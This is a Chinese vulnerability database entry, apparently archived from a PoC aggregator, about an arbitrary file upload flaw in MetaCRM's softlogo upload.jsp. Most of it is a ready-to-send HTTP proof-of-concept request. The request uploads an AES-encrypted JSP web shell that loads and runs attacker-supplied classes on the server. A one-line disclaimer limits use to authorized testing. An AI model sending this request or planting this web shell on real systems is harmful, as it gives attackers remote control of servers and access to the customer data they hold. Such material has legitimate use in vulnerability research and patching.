---
title: MetaCRM /softlogo/file2.jsp 路径存在任意文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: ''
product: MetaCRM
published: '2023-03-14'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/c75c5229-2b51-4b96-8f61-62057de99658
biupoc_url: https://poc.biu.life/ti/yVdWLRFyZhkQ09ClDC8HOrkx8_TORZIQ6vRA173gDRjZoMMy8CFViqjjk7SE0c9U8lMUJtEA5DvUVsalG8Mr8_OxLbzFbW657vAxFWNe19kO7jtea3YpSDhsmA
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/MetaCRM/MetaCRM%E5%AE%A2%E6%88%B7%E5%85%B3%E7%B3%BB%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2722860.html
- https://leeyuxun.github.io/MetaCRM6%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
- https://cn-sec.com/archives/2742752.html
- https://cn-sec.com/archives/3909787.html
- https://www.ddpoc.com/DVB-2024-7039.html
---

# MetaCRM /softlogo/file2.jsp 路径存在任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/yVdWLRFyZhkQ09ClDC8HOrkx8_TORZIQ6vRA173gDRjZoMMy8CFViqjjk7SE0c9U8lMUJtEA5DvUVsalG8Mr8_OxLbzFbW657vAxFWNe19kO7jtea3YpSDhsmA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：MetaCRM
- **收录日期**：2023-03-14
- **PoC 状态**：Public

## 描述

MetaCRM是一款智能平台化客户关系管理软件，通过提升企业管理和协同办公，全面提高企业管理水平和运营效率，帮助企业实现卓越管理。 该系统/develop/systparam/softlogo/upload.jsp文件存在任意文件上传漏洞 攻击者可利用该漏洞上传恶意文件到服务器，写入后门，获取服务器权限(WooYun-2015-0158410)。

## PoC

```http
POST /develop/systparam/softlogo/upload.jsp?key=null&form=null&field=null&filetitle=null&folder=null& HTTP/1.1
Host: {{Hostname}}
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 1738
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary0Mh3BfgWszxRFokh
Referer: http://x.x.x.x/develop/systparam/softlogo/file2.jsp
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36

------WebKitFormBoundary0Mh3BfgWszxRFokh
Content-Disposition: form-data; name="file"; filename="33353.jsp"
Content-Type: text/plain

<%! String xc="3c6e0b8a9c15224a"; class X extends ClassLoader{public X(ClassLoader z){super(z);}public Class Q(byte[] cb){return super.defineClass(cb, 0, cb.length);} }public byte[] x(byte[] s,boolean m){ try{javax.crypto.Cipher c=javax.crypto.Cipher.getInstance("AES");c.init(m?1:2,new javax.crypto.spec.SecretKeySpec(xc.getBytes(),"AES"));return c.doFinal(s); }catch (Exception e){return null; }}
%><%try{byte[] data=new byte[Integer.parseInt(request.getHeader("Content-Length"))];java.io.InputStream inputStream= request.getInputStream();int _num=0;while ((_num+=inputStream.read(data,_num,data.length))<data.length);data=x(data, false);if (session.getAttribute("UHtfcu3il")==null){session.setAttribute("UHtfcu3il",new X(this.getClass().getClassLoader()).Q(data));}else{Object f=((Class)session.getAttribute("UHtfcu3il")).newInstance();java.io.ByteArrayOutputStream arrOut=new java.io.ByteArrayOutputStream();f.equals(data);f.equals(arrOut);f.equals(request);f.toString();response.getOutputStream().write(x(arrOut.toByteArray(), true));} }catch (Exception e){}
%>
------WebKitFormBoundary0Mh3BfgWszxRFokh
Content-Disposition: form-data; name="key"

null
------WebKitFormBoundary0Mh3BfgWszxRFokh
Content-Disposition: form-data; name="form"

null
------WebKitFormBoundary0Mh3BfgWszxRFokh
Content-Disposition: form-data; name="field"

null
------WebKitFormBoundary0Mh3BfgWszxRFokh
Content-Disposition: form-data; name="filetitile"

null
------WebKitFormBoundary0Mh3BfgWszxRFokh
Content-Disposition: form-data; name="filefolder"

null
------WebKitFormBoundary0Mh3BfgWszxRFokh--
```

独立文件：[`pocs/2023/2023_metacrm-softlogo-file2-jsp-路径存在任意文件上传漏洞.http`](../../pocs/2023/2023_metacrm-softlogo-file2-jsp-路径存在任意文件上传漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/c75c5229-2b51-4b96-8f61-62057de99658
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/MetaCRM/MetaCRM%E5%AE%A2%E6%88%B7%E5%85%B3%E7%B3%BB%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2722860.html
- https://leeyuxun.github.io/MetaCRM6%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
- https://cn-sec.com/archives/2742752.html
- https://cn-sec.com/archives/3909787.html
- https://www.ddpoc.com/DVB-2024-7039.html
